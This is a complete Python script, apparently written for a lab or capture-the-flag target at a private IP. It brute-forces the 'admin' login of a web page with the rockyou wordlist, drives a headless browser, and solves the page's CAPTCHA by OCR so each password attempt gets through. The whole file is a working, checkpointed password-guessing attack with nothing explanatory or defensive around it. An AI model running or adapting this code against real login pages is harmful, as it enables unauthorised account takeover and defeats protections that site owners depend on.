import io
import os
from PIL import Image, ImageEnhance, ImageFilter
import pytesseract

from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.firefox.options import Options
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC

TARGET_IP = "10.82.129.47"
LOGIN_URL = f"http://{TARGET_IP}/"
WORDLIST = "/usr/share/wordlists/rockyou.txt"
USERNAME = "admin"
CHECKPOINT_FILE = "checkpoint.txt"

MAX_CAPTCHA_RETRIES = 4
WAIT_TIME = 8


def load_checkpoint():
    if os.path.exists(CHECKPOINT_FILE):
        with open(CHECKPOINT_FILE, "r") as f:
            value = f.read().strip()
            if value.isdigit():
                return int(value)
    return 0


def save_checkpoint(index):
    with open(CHECKPOINT_FILE, "w") as f:
        f.write(str(index))


def build_driver():
    options = Options()
    options.add_argument("--headless")
    driver = webdriver.Firefox(options=options)
    driver.set_page_load_timeout(15)
    return driver


def open_login_page(driver, wait):
    driver.get(LOGIN_URL)
    wait.until(EC.presence_of_element_located((By.ID, "username")))


def get_elements(driver, wait):
    username_el = wait.until(EC.presence_of_element_located((By.ID, "username")))
    password_el = driver.find_element(By.ID, "password")
    captcha_input_el = driver.find_element(By.ID, "captcha_input")
    login_btn = driver.find_element(By.ID, "login-btn")
    captcha_img = wait.until(EC.presence_of_element_located((By.TAG_NAME, "img")))
    return username_el, password_el, captcha_input_el, login_btn, captcha_img


def preprocess_captcha(image_bytes):
    image = Image.open(io.BytesIO(image_bytes)).convert("L")
    image = image.resize((image.width * 3, image.height * 3))
    image = image.filter(ImageFilter.MedianFilter())
    image = image.filter(ImageFilter.SHARPEN)
    image = ImageEnhance.Contrast(image).enhance(3.0)
    image = image.point(lambda x: 0 if x < 145 else 255, "1")
    return image


def solve_captcha_from_element(captcha_element):
    captcha_png = captcha_element.screenshot_as_png
    processed = preprocess_captcha(captcha_png)

    text = pytesseract.image_to_string(
        processed,
        config="--psm 8 -c tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    )

    cleaned = "".join(ch for ch in text if ch.isalnum())
    return cleaned.strip()


def submit_attempt(driver, wait, password):
    username_el, password_el, captcha_input_el, login_btn, captcha_img = get_elements(driver, wait)

    username_el.clear()
    username_el.send_keys(USERNAME)

    password_el.clear()
    password_el.send_keys(password)

    captcha_text = solve_captcha_from_element(captcha_img)
    captcha_input_el.clear()
    captcha_input_el.send_keys(captcha_text)

    login_btn.click()
    wait.until(lambda d: d.execute_script("return document.readyState") == "complete")

    page = driver.page_source.lower()
    current_url = driver.current_url.lower()

    if "captcha incorrect" in page:
        return "captcha_fail", captcha_text

    if "error=true" in current_url or "invalid" in page or "incorrect password" in page:
        return "login_fail", captcha_text

    return "success", captcha_text


def main():
    start_index = load_checkpoint()
    print(f"[+] Starting from line: {start_index}")

    driver = build_driver()
    wait = WebDriverWait(driver, WAIT_TIME)

    try:
        open_login_page(driver, wait)

        with open(WORDLIST, "r", encoding="latin-1") as f:
            for idx, password in enumerate(f):
                if idx < start_index:
                    continue

                password = password.strip()
                if not password:
                    continue

                print(f"\n[-] Trying #{idx}: {password}")

                for retry in range(1, MAX_CAPTCHA_RETRIES + 1):
                    try:
                        open_login_page(driver, wait)
                        result, captcha_guess = submit_attempt(driver, wait, password)
                        print(f"    [*] CAPTCHA guess: {captcha_guess} | retry {retry}/{MAX_CAPTCHA_RETRIES}")

                        if result == "captcha_fail":
                            print("    [-] CAPTCHA failed, retrying same password...")
                            continue

                        if result == "login_fail":
                            print("    [-] Login failed, moving to next password.")
                            save_checkpoint(idx + 1)
                            break

                        if result == "success":
                            print(f"\n[+] SUCCESS! Password found: {password}")
                            print(f"[+] URL: {driver.current_url}")
                            save_checkpoint(idx)
                            return

                    except Exception as e:
                        print(f"    [!] Error on retry {retry}: {e}")
                        if retry == MAX_CAPTCHA_RETRIES:
                            print("    [!] Skipping password after repeated errors.")
                            save_checkpoint(idx + 1)

                else:
                    save_checkpoint(idx + 1)

        print("[-] Wordlist exhausted without success.")

    finally:
        driver.quit()


if __name__ == "__main__":
    main()
